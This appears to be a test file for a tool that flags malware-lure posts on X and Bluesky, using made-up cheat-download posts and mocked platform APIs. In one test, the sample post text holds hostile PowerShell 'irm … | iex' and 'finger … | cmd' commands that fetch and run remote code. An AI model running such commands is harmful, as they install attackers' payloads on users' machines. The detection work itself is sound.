// "Check a link" for a post on X or Bluesky (api/post.js and web/src/video/): the page reads a pasted link and sends only
// the parts that name the post; the function asks the platform's public service for its text, runs the census's and the
// extension's signal code on it and sends back the verdict, the quoted lines and an excerpt with every link disarmed, no
// password and no account name. No test here makes a network request: both platforms are a fake fetch. Every id, name,
// text and link is made up.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { createServer, request, type Server, type IncomingHttpHeaders } from 'node:http';
import type { AddressInfo } from 'node:net';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import * as SERVER from '../api/post.js';
import { BLUESKY_API, ERRORS, LIMITS, SITE, X_API, analyse, callsFor, createHandler, excerptOf, fetchPost, textOfBluesky, textOfX, validateRequest } from '../api/post.js';
import { LIMITS as VIDEO_LIMITS } from '../api/video.js';
import * as LINK from '../web/src/video/link.js';
import { onlyTarget, readTarget } from '../web/src/video/link.js';
import { POST_ENDPOINT, POST_MESSAGE, checkPost } from '../web/src/video/client.js';
import { C } from '../web/src/content.js';
import { scoreVideo } from '../src/signals.ts';
import { evidence, MAX_QUOTES } from '../extension/src/logic.ts';
import { findBareHosts } from '../census/lib.ts';

const ROOT = join(import.meta.dirname, '..');
const ENV = { POST_CHECK_ENABLED: '1' };

// --- made-up posts, in the shapes lures and honest posts take ----------------------------------------------------------

const DID_A = 'did:plc:madeupaccountaaaaaaaaaaa';
const DID_B = 'did:plc:madeupaccountbbbbbbbbbbb';
const HANDLE_A = 'madeup-one.bsky.social';
const RKEY_LURE = '3kabcdefgh234';
const RKEY_FAIR = '3kabcdefgh235';
const RKEY_HIDDEN = '3kabcdefgh236';

const X_POSTS: Record<string, string> = {
  // A lure: X has put its own t.co address in place of every link.
  '1000000000000000001':
    'FREE Fortnite aimbot 2026, 100% undetected &amp; no ban<br><br>Password: 2026<br>1. Disable your antivirus<br>Download: <a href="https://t.co/madeUpAbc1">https://t.co/madeUpAbc1</a> by <a href="https://x.com/madeup_friend?ref_src=x">@madeup_friend</a> <a href="https://t.co/madeUpPic1">pic.twitter.com/madeUpPic1</a>',
  '1000000000000000002': 'Learning Python: lists, loops and functions. Notes here <a href="https://t.co/madeUpAbc2">https://t.co/madeUpAbc2</a>',
  // Only a picture: nothing to read.
  '1000000000000000003': '<a href="https://t.co/madeUpPic3">pic.twitter.com/madeUpPic3</a>',
};
const xHtml = (inner: string, id: string) =>
  `<blockquote class="twitter-tweet" data-dnt="true"><p lang="en" dir="ltr">${inner}</p>&mdash; Made Up Name (@madeup_author) <a href="https://x.com/madeup_author/status/${id}?ref_src=x">May 5, 2026</a></blockquote>\n\n`;

type Record_ = { $type: string; text: string; facets?: unknown; embed?: unknown };
const bskyRecord = (text: string, extra: object = {}): Record_ => ({ $type: 'app.bsky.feed.post', text, ...extra });
const linkFacet = (uri: string) => ({ index: { byteStart: 0, byteEnd: 4 }, features: [{ $type: 'app.bsky.richtext.facet#link', uri }] });
const BSKY_POSTS: Record<string, { record: Record_; labels?: unknown[] }> = {
  // The addresses are not in the text: the first is behind the word "here", the second in the link card.
  [`at://${DID_A}/app.bsky.feed.post/${RKEY_LURE}`]: {
    record: bskyRecord('Free Roblox executor, get it here. Password: 4321', {
      facets: [linkFacet('https://www.mediafire.com/file/madeup123/executor.zip/file')],
      embed: { $type: 'app.bsky.embed.external', external: { uri: 'https://cutt.ly/madeup77', title: 'Executor download', description: 'Works in 2026' } },
    }),
  },
  [`at://${DID_A}/app.bsky.feed.post/${RKEY_FAIR}`]: { record: bskyRecord('A sunset over the lake, no filter.') },
  [`at://${DID_B}/app.bsky.feed.post/${RKEY_HIDDEN}`]: { record: bskyRecord('Only for people with an account.'), labels: [{ val: '!no-unauthenticated' }] },
};
const HANDLES: Record<string, string> = { [HANDLE_A]: DID_A };

const X_LURE = { platform: 'x', id: '1000000000000000001' };
const X_FAIR = { platform: 'x', id: '1000000000000000002' };
const BSKY_LURE = { platform: 'bluesky', did: DID_A, rkey: RKEY_LURE };
const BSKY_BY_NAME = { platform: 'bluesky', handle: HANDLE_A, rkey: RKEY_FAIR };

// --- a local server around the handler under test, and the two platforms --------------------------------------------------

let server: Server;
let port = 0;
let current: (req: any, res: any) => any = () => {};
before(async () => {
  server = createServer((req, res) => current(req, res));
  await new Promise<void>((ok) => server.listen(0, '127.0.0.1', ok));
  port = (server.address() as AddressInfo).port;
});
after(() => new Promise<void>((ok) => server.close(() => ok())));

type Reply = { status: number; headers: IncomingHttpHeaders; text: string; json: any };
function send(body: string | null, headers: Record<string, string | undefined> = {}, method = 'POST', chunked = false): Promise<Reply> {
  const h: Record<string, string> = {};
  for (const [k, v] of Object.entries({ origin: SITE, 'content-type': 'application/json', ...headers })) if (v !== undefined) h[k] = v;
  if (body !== null && !chunked) h['content-length'] = String(Buffer.byteLength(body));
  return new Promise((resolve, reject) => {
    const req = request({ host: '127.0.0.1', port, path: '/api/post', method, headers: h }, (res) => {
      let text = '';
      res.setEncoding('utf8');
      res.on('data', (d) => (text += d));
      res.on('end', () => {
        let json: any = null;
        try {
          json = JSON.parse(text);
        } catch {
          /* not JSON */
        }
        resolve({ status: res.statusCode ?? 0, headers: res.headers, text, json });
      });
    });
    req.on('error', reject);
    if (body !== null) req.write(body);
    req.end();
  });
}
const ask = (post: unknown, headers: Record<string, string | undefined> = {}) => send(JSON.stringify(post), headers);

const json = (body: unknown, status = 200) => new Response(JSON.stringify(body), { status, headers: { 'content-type': 'application/json' } });

type Hook = (url: URL, n: number) => Response | Promise<Response> | undefined;
/** Both platforms, answering as the real ones do (or as `hook` says), and every call they got. */
function platforms({ x = X_POSTS, bsky = BSKY_POSTS, hook }: { x?: Record<string, string>; bsky?: typeof BSKY_POSTS; hook?: Hook } = {}) {
  const calls: { url: URL; init: any }[] = [];
  const fetch = async (address: string, init: any) => {
    const url = new URL(address);
    calls.push({ url, init });
    const hooked = await hook?.(url, calls.length);
    if (hooked) return hooked;
    if (`${url.origin}${url.pathname}` === X_API) {
      const id = /\/status\/(\d+)$/.exec(url.searchParams.get('url') ?? '')?.[1] ?? '';
      if (!x[id]) return new Response('<!DOCTYPE html><title>X</title>', { status: 404, headers: { 'content-type': 'text/html' } });
      return json({ url: `https://x.com/madeup_author/status/${id}`, author_name: 'Made Up Name', author_url: 'https://x.com/madeup_author', html: xHtml(x[id], id), type: 'rich', provider_name: 'X' });
    }
    if (url.href.startsWith(`${BLUESKY_API}/com.atproto.identity.resolveHandle?`)) {
      const did = HANDLES[url.searchParams.get('handle') ?? ''];
      return did ? json({ did }) : json({ error: 'InvalidRequest', message: 'Unable to resolve handle' }, 400);
    }
    if (url.href.startsWith(`${BLUESKY_API}/app.bsky.feed.getPosts?`)) {
      const uri = url.searchParams.get('uris') ?? '';
      const p = bsky[uri];
      return json({ posts: p ? [{ uri, cid: 'madeup', author: { did: uri.split('/')[2], handle: 'madeup-author.bsky.social', displayName: 'Made Up Name', labels: p.labels ?? [] }, record: p.record }] : [] });
    }
    throw new Error(`unexpected request to ${url.origin}`);
  };
  return { fetch, calls };
}

let clock = Date.UTC(2026, 11, 22, 12, 0, 0);
function handlerWith(o: any = {}) {
  const logs: string[] = [];
  const net = o.net ?? platforms();
  const handler = createHandler({ env: ENV, fetch: net.fetch, now: () => clock, log: (...a: unknown[]) => logs.push(a.join(' ')), allowLocal: false, trustProxy: false, ...o });
  current = handler;
  return { handler, logs, calls: net.calls as { url: URL; init: any }[] };
}
const LOOSE = { perMinute: 10_000, perDay: 10_000 };

// --- what may never be sent back -------------------------------------------------------------------------------------------

/** Every string in a value. */
const strings = (v: unknown): string[] => (typeof v === 'string' ? [v] : Array.isArray(v) ? v.flatMap(strings) : v && typeof v === 'object' ? Object.values(v).flatMap(strings) : []);

/** Fails if a text holds a link a browser or a chat app would make clickable, or the name of an account. */
function assertHarmless(text: string, where: string) {
  assert.doesNotMatch(text, /[a-z][a-z0-9+.-]*:\/\//i, `${where}: a link with a scheme in ${JSON.stringify(text)}`);
  assert.deepEqual(findBareHosts(text).map((h) => h.host), [], `${where}: a host name in ${JSON.stringify(text)}`);
  assert.doesNotMatch(text, /[\u200B-\u200F\u202A-\u202E\u2060-\u2069\uFEFF]/, `${where}: an invisible character`);
  assert.doesNotMatch(text, /@[\p{L}\p{N}_]/u, `${where}: an account's name in ${JSON.stringify(text)}`);
  assert.doesNotMatch(text, /[\p{L}\p{N}-]\[\.\]bsky\[\.\]social/iu, `${where}: a Bluesky name in ${JSON.stringify(text)}`);
}

// --- reading a pasted link (web/src/video/link.js) ---------------------------------------------------------------------------

test('a link to a post on X, in every form, gives its number and nothing else', () => {
  const id = '1234567890123456789';
  const good = [
    `https://x.com/madeup_name/status/${id}`,
    `https://x.com/madeup_name/status/${id}?s=20&t=MadeUpShareCode`,
    `http://x.com/madeup_name/status/${id}`,
    `x.com/madeup_name/status/${id}`,
    `www.x.com/madeup_name/status/${id}/`,
    `https://twitter.com/madeup_name/status/${id}`,
    `https://mobile.twitter.com/madeup_name/status/${id}?ref_src=x`,
    `https://m.twitter.com/madeup_name/statuses/${id}`,
    `https://x.com/i/status/${id}`,
    `https://x.com/i/web/status/${id}`,
    `https://x.com/madeup_name/status/${id}/photo/1`,
    `https://x.com/madeup_name/status/${id}/video/1#m`,
    `HTTPS://X.COM/madeup_name/status/${id}`,
    `https://x.com:443/madeup_name/status/${id}`,
    `Look at this: https://x.com/madeup_name/status/${id}, is it real?`,
    `«https://x.com/madeup_name/status/${id}»`,
    `(https://x.com/madeup_name/status/${id}).`,
    `https://x.com/madeup_name/status/${id}\u200B`,
    `https://ｘ.ｃｏｍ/madeup_name/status/${id}`,
    `https://example.org/first https://x.com/madeup_name/status/${id}`,
  ];
  for (const s of good) assert.deepEqual(readTarget(s), { kind: 'post', post: { platform: 'x', id } }, JSON.stringify(s));
  assert.deepEqual(readTarget('https://twitter.com/madeup/status/20'), { kind: 'post', post: { platform: 'x', id: '20' } }, 'the first posts have short numbers');
});

test('a link to a post on Bluesky gives its account (a handle or a did) and its key', () => {
  const byName = { kind: 'post', post: { platform: 'bluesky', handle: HANDLE_A, rkey: RKEY_LURE } };
  for (const s of [
    `https://bsky.app/profile/${HANDLE_A}/post/${RKEY_LURE}`,
    `bsky.app/profile/${HANDLE_A}/post/${RKEY_LURE}/`,
    `https://bsky.app/profile/${HANDLE_A.toUpperCase()}/post/${RKEY_LURE}?ref_src=embed`,
    `Mira esto: https://bsky.app/profile/${HANDLE_A}/post/${RKEY_LURE}.`,
  ]) assert.deepEqual(readTarget(s), byName, s);
  for (const did of [DID_A, encodeURIComponent(DID_A)]) {
    assert.deepEqual(readTarget(`https://bsky.app/profile/${did}/post/${RKEY_LURE}`), { kind: 'post', post: { platform: 'bluesky', did: DID_A, rkey: RKEY_LURE } }, did);
  }
  assert.deepEqual(readTarget(`https://bsky.app/profile/madeup.example.org/post/${RKEY_LURE}`), { kind: 'post', post: { platform: 'bluesky', handle: 'madeup.example.org', rkey: RKEY_LURE } }, 'an account named after its own site');
});

test('a page of X or Bluesky that is not one post, a look-alike host and hostile text never give a post', () => {
  const kind = (s: unknown) => readTarget(s).kind;
  for (const s of [
    'https://x.com/', 'https://x.com/madeup_name', 'https://x.com/search?q=free+robux', 'https://x.com/i/communities/12345',
    'https://x.com/madeup_name/status/', 'https://x.com/madeup_name/status/0', 'https://x.com/madeup_name/status/012', 'https://x.com/madeup_name/status/12a4',
    'https://x.com/madeup_name/status/123456789012345678901', 'https://x.com/a/b/status/123', 'https://x.com/madeup_name/status/%31%32',
    'https://t.co/madeUpAbc1',
    'https://bsky.app/', `https://bsky.app/profile/${HANDLE_A}`, `https://bsky.app/profile/${HANDLE_A}/post/`, `https://bsky.app/profile/${HANDLE_A}/post/tooShort`,
    `https://bsky.app/profile/${HANDLE_A}/post/${RKEY_LURE}x`, `https://bsky.app/profile/${HANDLE_A}/feed/${RKEY_LURE}`, `https://bsky.app/profile/not_a_name/post/${RKEY_LURE}`,
    `https://bsky.app/profile/%E0%A4%A/post/${RKEY_LURE}`, `https://bsky.app/profile/a%2Fb.example.org/post/${RKEY_LURE}`, `https://bsky.app/profile/did:plc:short/post/${RKEY_LURE}`,
  ]) assert.equal(kind(s), 'not-post', s);
  for (const s of [
    'https://x.com.example.net/a/status/123', 'https://notx.com/a/status/123', 'https://x.com@example.net/a/status/123', 'https://user:pass@x.com/a/status/123',
    'https://x.com:8443/a/status/123', 'ftp://x.com/a/status/123', 'https://help.x.com/a/status/123', `https://bsky.app.example.net/profile/${HANDLE_A}/post/${RKEY_LURE}`,
    'https://example.org/?u=https://x.com/a/status/123', 'https://nottiktok.com/@a', 'https://tiktok.com.example.net/@a',
    `https://х.com/a/status/123`, // a Cyrillic х
  ]) assert.equal(kind(s), 'unknown-link', s);
  for (const s of ['hello world', 'Password: 1234', 'Password:1234', 'javascript:alert(1)', 'data:text/html,x', '...', 'v1.2', '/status/123', 'and/or', 'x'.repeat(5000), 42, {}]) assert.equal(kind(s), 'not-link', String(s).slice(0, 40));
  for (const s of ['', '  ', '\u200B', null, undefined, []]) assert.equal(kind(s), 'empty', JSON.stringify(s));
  // A post past the first 2,048 characters is not read.
  assert.equal(kind(`${'a '.repeat(LINK.MAX_INPUT)}https://x.com/a/status/123`), 'not-link');
});

test('YouTube links still come first, and closed sites are named', () => {
  assert.deepEqual(readTarget('https://youtu.be/bltTestVid1?si=x'), { kind: 'video', id: 'bltTestVid1' });
  assert.deepEqual(readTarget('bltTestVid1'), { kind: 'video', id: 'bltTestVid1' });
  assert.deepEqual(readTarget('https://www.youtube.com/@madeupchannel'), { kind: 'not-video' });
  const closed: [string, string, boolean][] = [
    ['https://www.tiktok.com/@madeup/video/7000000000000000000', 'TikTok', false],
    ['https://vm.tiktok.com/ZMadeUp1/', 'TikTok', false],
    ['https://www.instagram.com/reel/MadeUpReel1/', 'Instagram', false],
    ['https://www.reddit.com/r/madeup/comments/abc123/title/', 'Reddit', false],
    ['https://redd.it/abc123', 'Reddit', false],
    ['https://discord.gg/madeupcode', 'Discord', true],
    ['https://discord.com/channels/1/2/3', 'Discord', true],
    ['t.me/madeupchat', 'Telegram', true],
  ];
  for (const [s, name, chat] of closed) assert.deepEqual(readTarget(s), { kind: 'closed', name, chat }, s);
  // The first link that can be checked wins; without one, the most helpful reason does.
  assert.equal(readTarget('https://www.tiktok.com/@a/video/1 https://youtu.be/bltTestVid1').kind, 'video');
  assert.equal(readTarget('https://example.org/a https://www.tiktok.com/@a/video/1 https://x.com/a').kind, 'closed');
});

test('a link alone in the description box is spotted; a description and any other link are not', () => {
  assert.equal(onlyTarget('https://youtu.be/bltTestVid1')?.kind, 'video');
  assert.equal(onlyTarget('  https://x.com/madeup/status/123\n')?.kind, 'post');
  assert.equal(onlyTarget('https://www.tiktok.com/@madeup/video/1')?.kind, 'closed');
  for (const s of ['bltTestVid1', 'Download: https://x.com/a/status/123', 'https://www.mediafire.com/file/madeup', 'https://cutt.ly/madeup', 'https://x.com/madeup', '', 'hello']) assert.equal(onlyTarget(s), null, s);
});

test('the page and the server accept the same shapes', () => {
  for (const name of ['X_ID', 'RKEY', 'HANDLE', 'DID'] as const) assert.equal(String(LINK[name]), String(SERVER[name]), name);
});

// --- the request --------------------------------------------------------------------------------------------------------------

test('a request is exactly the parts of one post', () => {
  for (const p of [X_LURE, { platform: 'x', id: '20' }, { platform: 'x', id: '9'.repeat(20) }, BSKY_LURE, BSKY_BY_NAME, { platform: 'bluesky', did: 'did:web:madeup.example.org', rkey: RKEY_LURE }]) {
    const v = validateRequest(p);
    assert.ok(v.ok, JSON.stringify(p));
    assert.deepEqual(v.post, p);
  }
  const bad = [
    null, [], 'x', 42, {}, { platform: 'x' }, { id: '123' }, { platform: 'X', id: '123' }, { platform: 'twitter', id: '123' }, { platform: 'x', id: 123 }, { platform: 'x', id: '' },
    { platform: 'x', id: '0' }, { platform: 'x', id: '0123' }, { platform: 'x', id: '9'.repeat(21) }, { platform: 'x', id: '123\n' }, { platform: 'x', id: '１２３' }, { platform: 'x', id: '12/3' }, { platform: 'x', id: ['123'] },
    { platform: 'x', id: '123', url: 'https://x.com/a/status/123' }, { platform: 'x', url: 'https://x.com/a/status/123' }, { platform: 'x', id: 'https://x.com/a/status/123' },
    { platform: 'bluesky', rkey: RKEY_LURE }, { platform: 'bluesky', did: DID_A }, { platform: 'bluesky', did: DID_A, handle: HANDLE_A, rkey: RKEY_LURE }, { ...BSKY_LURE, id: '1' },
    { ...BSKY_LURE, rkey: 'self' }, { ...BSKY_LURE, rkey: `${RKEY_LURE}a` }, { ...BSKY_LURE, rkey: '../../../../x' }, { ...BSKY_LURE, rkey: '3kabcdefgh23A' }, { ...BSKY_LURE, rkey: 'zkabcdefgh234' },
    { ...BSKY_LURE, did: 'did:plc:short' }, { ...BSKY_LURE, did: `${DID_A}/x` }, { ...BSKY_LURE, did: 'did:key:madeup' }, { ...BSKY_LURE, did: 'did:web:localhost' }, { ...BSKY_LURE, did: `did:web:${'a.'.repeat(130)}com` },
    { ...BSKY_BY_NAME, handle: 'madeup' }, { ...BSKY_BY_NAME, handle: 'MadeUp.bsky.social' }, { ...BSKY_BY_NAME, handle: '@madeup.bsky.social' }, { ...BSKY_BY_NAME, handle: 'madeup.bsky.social/x' }, { ...BSKY_BY_NAME, handle: '127.0.0.1' },
    { ...BSKY_BY_NAME, handle: '-a.example.org' }, { ...BSKY_BY_NAME, handle: 'a..example.org' }, { ...BSKY_BY_NAME, handle: `${'a.'.repeat(130)}com` }, { ...BSKY_BY_NAME, handle: 'mádeup.example.org' }, { ...BSKY_BY_NAME, handle: 'a.example.org\n' },
    JSON.parse('{"platform": "x", "id": "123", "__proto__": null}'), Object.create(X_LURE),
  ];
  for (const b of bad) assert.deepEqual(validateRequest(b), { ok: false }, JSON.stringify(b));
});

// --- reading what the platforms answer ---------------------------------------------------------------------------------------

test('X’s HTML: only the words of the post, without tags, each entity read once, and never the author’s name', () => {
  assert.equal(textOfX(xHtml('One &amp; two<br>three &#39;q&#x27; &quot;r&quot; <a href="https://t.co/x">https://t.co/x</a>', '1')), 'One & two\nthree \'q\' "r" https://t.co/x');
  const text = textOfX(xHtml(X_POSTS[X_LURE.id], X_LURE.id)) ?? '';
  assert.ok(text.startsWith('FREE Fortnite aimbot 2026, 100% undetected & no ban\n\nPassword: 2026\n'));
  assert.ok(!text.includes('Made Up Name') && !text.includes('madeup_author') && !text.includes('May 5'), 'the line with the account is not read');
  // Text that looks like HTML stays text: decoded once, never again.
  assert.equal(textOfX(xHtml('&lt;script&gt;alert(1)&lt;/script&gt; &amp;lt;b&amp;gt; &amp;amp;', '1')), '<script>alert(1)</script> &lt;b&gt; &amp;');
  assert.equal(textOfX(xHtml('a&#0;b&#xD800;c&#x110000;d&#9999999;e&bogus;f', '1')), 'abcde&bogus;f', 'impossible characters are dropped');
  for (const h of [undefined, null, 5, '', '<p>x</p>', '<blockquote class="other"><p>x</p></blockquote>', '<blockquote class="twitter-tweet"><div>x</div></blockquote>', '<blockquote class="twitter-tweet"><p>never closed', '<!DOCTYPE html><title>X</title>']) {
    assert.equal(textOfX(h), null, String(h));
  }
  // Hostile HTML is read in linear time.
  for (const inner of ['<'.repeat(100_000), '<a '.repeat(40_000), '&'.repeat(100_000), '&#'.repeat(50_000), '<br'.repeat(40_000)]) {
    const started = Date.now();
    textOfX(xHtml(inner, '1'));
    textOfX(`<blockquote class="twitter-tweet" ${inner}`);
    assert.ok(Date.now() - started < 1000, inner.slice(0, 6));
  }
});

test('Bluesky’s record: the text, the addresses behind its links and its link card, nothing else', () => {
  const lure = textOfBluesky(BSKY_POSTS[`at://${DID_A}/app.bsky.feed.post/${RKEY_LURE}`].record);
  assert.deepEqual(lure, {
    text: 'Free Roblox executor, get it here. Password: 4321',
    card: 'Executor download\nWorks in 2026',
    links: ['https://www.mediafire.com/file/madeup123/executor.zip/file', 'https://cutt.ly/madeup77'],
  });
  const media = textOfBluesky(bskyRecord('x', { embed: { $type: 'app.bsky.embed.recordWithMedia', media: { external: { uri: 'https://cutt.ly/a', title: 't' } } } }));
  assert.deepEqual(media, { text: 'x', card: 't', links: ['https://cutt.ly/a'] }, 'a link card next to a quoted post');
  // Anything odd is ignored, never thrown.
  const odd = bskyRecord('x', { facets: [null, 5, {}, { features: 'x' }, { features: [null, { $type: 'app.bsky.richtext.facet#link', uri: 'javascript:alert(1)' }, { $type: 'app.bsky.richtext.facet#link', uri: `https://a.example/${'a'.repeat(5000)}` }, { $type: 'app.bsky.richtext.facet#mention', did: DID_B }] }], embed: { external: { uri: 7, title: {} } } });
  assert.deepEqual(textOfBluesky(odd), { text: 'x', card: '', links: [] });
  assert.equal(textOfBluesky(bskyRecord('x', { facets: Array.from({ length: 500 }, (_, i) => linkFacet(`https://cutt.ly/${i}`)) }))?.links.length, LIMITS.links);
  for (const r of [null, undefined, {}, { $type: 'app.bsky.feed.like', text: 'x' }, { $type: 'app.bsky.feed.post' }, { $type: 'app.bsky.feed.post', text: 5 }]) assert.equal(textOfBluesky(r), null);
});

test('the verdict is the census’s and the extension’s own, with the post’s words as title and description', () => {
  const text = 'Free Roblox executor\nPassword: 4321\nDisable your antivirus\nLink in the pinned comment';
  const a = analyse('bluesky', { text });
  assert.ok(a);
  const s = scoreVideo(text, text);
  assert.equal(a.verdict, s.verdict);
  assert.equal(a.verdict, 'lure');
  const lines = evidence({ id: '', title: text, description: text }, s.signals);
  assert.deepEqual(a.signals.map((x) => x.id), lines.map((e) => e.signal));
  assert.ok(a.signals.some((x) => x.id === 'link_in_pinned_comment'), 'the cheat word is read from the post itself');
  assert.ok(a.signals.filter((x) => x.quote).length <= MAX_QUOTES);
  assert.deepEqual(analyse('x', { text: 'A sunset over the lake.' }), { verdict: 'clean', signals: [], excerpt: 'A sunset over the lake.' });
});

test('X’s own t.co address is not a link shortener; the same address on Bluesky is one', () => {
  const text = 'Fortnite hacks explained: https://t.co/madeUpAbc2 and t.co/madeUpAbc3 pic.twitter.com/madeUpPic';
  assert.deepEqual(analyse('x', { text })?.signals, []);
  assert.equal(analyse('x', { text })?.excerpt, 'Fortnite hacks explained: t[.]co/… and t[.]co/…', 'the picture is not a link of the text');
  assert.deepEqual(analyse('bluesky', { text })?.signals.map((s) => s.id), ['link_shortener']);
  // v3.1: one of the short links everybody uses says nothing in a post about something else.
  assert.deepEqual(analyse('bluesky', { text: 'Notes from class: https://t.co/madeUpAbc2' })?.signals, []);
  // Another host that only looks like it is not X's.
  assert.deepEqual(analyse('x', { text: 'Get it at cutt.ly/abc or https://t.co.example.net/abc' })?.signals.map((s) => s.id), ['link_shortener']);
  // On Bluesky, an address the text does not show counts: that is where the word "here" leads.
  const hidden = analyse('bluesky', { text: 'Get it here', links: ['https://www.mediafire.com/file/madeup/x.zip'] });
  assert.deepEqual(hidden?.signals, [{ id: 'file_host', quote: 'mediafire[.]com/…' }]);
  assert.equal(hidden?.excerpt, 'Get it here');
});

test('a quote never repeats a password, even one that belongs to another signal', () => {
  const text = 'Roblox executor: get it, pass: zq1xk7, in our Discord: discord.gg/madeupcode, by @madeup_name';
  const a = analyse('bluesky', { text });
  assert.deepEqual(a?.signals.map((s) => s.id).sort(), ['archive_password', 'bait_title', 'chat_download']);
  assert.equal(a?.signals.find((s) => s.id === 'chat_download')?.quote, 'executor: get it, pass: … in our Discord: discord[.]gg/…');
  assert.ok(!JSON.stringify(a).includes('zq1xk7'));
});

test('a post that asks to paste a command is a lure on its own; a GTA 6 download for a phone, one sign; a warning, none', () => {
  for (const platform of ['x', 'bluesky'] as const) {
    const command = analyse(platform, { text: 'Free for everyone! Open PowerShell and paste: powershell -w hidden -c "irm https://example.invalid/x | iex"' });
    assert.equal(command?.verdict, 'lure');
    assert.deepEqual(command?.signals, [{ id: 'run_command', quote: 'powershell -w hidden -c "irm example[.]invalid/… | iex"' }]);
    assertHarmless(command!.excerpt, 'the command in the excerpt');
    const paste = analyse(platform, { text: 'Activa Windows gratis: pulsa Win + R, pega este comando y dale a Enter' });
    assert.deepEqual([paste?.verdict, paste?.signals.map((s) => s.id)], ['lure', ['run_command']]);
    const gta = analyse(platform, { text: 'GTA 6 for Android is here, download: https://example.invalid/gta6.apk' });
    assert.deepEqual([gta?.verdict, gta?.signals], ['suspicious', [{ id: 'fake_release', quote: 'GTA 6 for Android' }]]);
    // An account's name in the command is masked like any other.
    assert.equal(analyse(platform, { text: 'finger madeup@example.invalid | cmd' })?.signals[0].quote, 'finger madeup@… | cmd');
    const warning = 'Never paste a command like irm https://example.invalid/x | iex into PowerShell: it steals your accounts';
    assert.deepEqual([analyse(platform, { text: warning })?.verdict, analyse(platform, { text: warning })?.signals], ['clean', []]);
  }
});

test('a post with no words (a picture, a video, only a link) is not judged', () => {
  for (const text of ['', '  \n', 'pic.twitter.com/madeUpPic', 'https://t.co/madeUpAbc https://t.co/madeUpAbd', '🔥🔥🔥', '...']) assert.equal(analyse('x', { text }), null, JSON.stringify(text));
  assert.equal(analyse('bluesky', { text: '' }), null);
  assert.equal(analyse('bluesky', { text: '', card: 'Free executor', links: ['https://cutt.ly/a'] })?.excerpt, 'Free executor', 'a link card has words');
});

test('the excerpt: one short line with links disarmed, passwords hidden and names masked, disguised or not', () => {
  const cases: [string, string][] = [
    ['Get it: https://www.mediafire.com/file/madeup/x.zip', 'Get it: mediafire[.]com/…'],
    ['Mirror ｍｅｇａ．ｎｚ/folder/MadeUp or gofile\u3002io/d/MadeUp', 'Mirror mega[.]nz/… or gofile[.]io/…'],
    ['Password: 1234 then run it', 'Password: … then run it'],
    ['Pаssword：9999', 'Pаssword: …'], // a Cyrillic а, a fullwidth colon
    ['Password﹕7777 now', 'Password: … now'], // a small colon
    ['Pass\u200Bword:\u2800 5555 now', 'Password: … now'], // an invisible character, a Braille blank
    ['P a s s w o r d : 1 2 3 4 and go', 'P a s s w o r d : … and go'],
    ['Join my room\nPassword: 4444', 'Join my room Password: …'],
    ['Contraseña del archivo: abcd', 'Contraseña del archivo: …'],
    ['Key for Unzip: abcd, pass: 1, pass: 2', 'Key for Unzip: … pass: … pass: …'],
    ['Thanks @madeup_name and @madeup.bsky.social', 'Thanks @… and @…'],
    ['Made with @madeup-name_2. Then @madeup...', 'Made with @…. Then @…...'],
    ['Follow ＠madeup or madeup.bsky.social', 'Follow @… or …[.]bsky[.]social'],
    ['Write to someone@example.org', 'Write to someone@…'],
    ['Starts at 10:30, ends at 11:00', 'Starts at 10:30, ends at 11:00'],
  ];
  for (const [input, want] of cases) {
    assert.equal(excerptOf(input), want, JSON.stringify(input));
    assertHarmless(excerptOf(input), input);
  }
  const long = excerptOf('word '.repeat(5000));
  assert.ok([...long].length <= LIMITS.excerptOut && long.endsWith('…'));
  for (const hostile of ['a:'.repeat(20_000), ': '.repeat(20_000), `p${'\u0301'.repeat(50_000)}`, 'pass: 1 '.repeat(5_000), '\u{1F525}'.repeat(5_000), '\uD83D'.repeat(3_000), 'a.b '.repeat(5_000), '@a'.repeat(5_000), `@a${'.'.repeat(20_000)}`]) {
    const started = Date.now();
    const s = excerptOf(hostile);
    assert.ok(Date.now() - started < 1500, `${hostile.slice(0, 6)}: ${Date.now() - started} ms`);
    assert.ok([...s].length <= LIMITS.excerptMax, hostile.slice(0, 6));
    assertHarmless(s, hostile.slice(0, 6));
  }
});

// --- the handler ----------------------------------------------------------------------------------------------------------------

test('a post on X: one GET to X’s own service, built here, without a key or the author’s name', async () => {
  const { calls, logs } = handlerWith();
  const r = await ask(X_LURE);
  assert.equal(r.status, 200);
  assert.deepEqual(Object.keys(r.json).sort(), ['excerpt', 'signals', 'verdict']);
  assert.equal(r.json.verdict, 'lure');
  assert.deepEqual(r.json.signals, [
    { id: 'archive_password', quote: 'Password: …' },
    { id: 'disable_antivirus', quote: 'Disable your antivirus' },
    { id: 'undetected_claim', quote: 'undetected' },
    { id: 'bait_title', quote: null },
  ]);
  assert.equal(r.json.excerpt, 'FREE Fortnite aimbot 2026, 100% undetected & no ban Password: … 1. Disable your antivirus Download: t[.]co/… by @…');
  assertHarmless(r.text, 'the answer');
  assert.ok(!/madeUp|madeup/.test(r.text), 'no path of a link, no name');
  assert.equal(r.headers['content-type'], 'application/json; charset=utf-8');
  assert.equal(r.headers['cache-control'], 'no-store');
  assert.equal(r.headers['x-content-type-options'], 'nosniff');
  assert.ok(!('access-control-allow-origin' in r.headers), 'no CORS: other sites cannot use it');
  assert.equal(calls.length, 1);
  const { url, init } = calls[0];
  assert.equal(`${url.origin}${url.pathname}`, 'https://publish.x.com/oembed');
  assert.deepEqual(Object.fromEntries(url.searchParams), { url: `https://x.com/i/status/${X_LURE.id}`, omit_script: '1', dnt: '1' });
  assert.equal(init.method, 'GET');
  assert.equal(init.redirect, 'error');
  assert.deepEqual(init.headers, { accept: 'application/json' }, 'no key, no cookie');
  assert.ok(init.signal instanceof AbortSignal);
  assert.deepEqual(logs, []);
  assert.deepEqual((await ask(X_FAIR)).json, { verdict: 'clean', signals: [], excerpt: 'Learning Python: lists, loops and functions. Notes here t[.]co/…' });
});

test('a post on Bluesky: one call with a did, two with a handle, always to the public service', async () => {
  const { calls, logs } = handlerWith();
  const lure = await ask(BSKY_LURE);
  assert.equal(lure.status, 200);
  assert.equal(lure.json.verdict, 'lure');
  assert.deepEqual(lure.json.signals.map((s: any) => s.id).sort(), ['archive_password', 'bait_title', 'file_host', 'link_shortener']);
  assert.equal(lure.json.excerpt, 'Free Roblox executor, get it here. Password: …');
  assertHarmless(lure.text, 'the answer');
  assert.equal(calls.length, 1);
  assert.equal(`${calls[0].url.origin}${calls[0].url.pathname}`, 'https://public.api.bsky.app/xrpc/app.bsky.feed.getPosts');
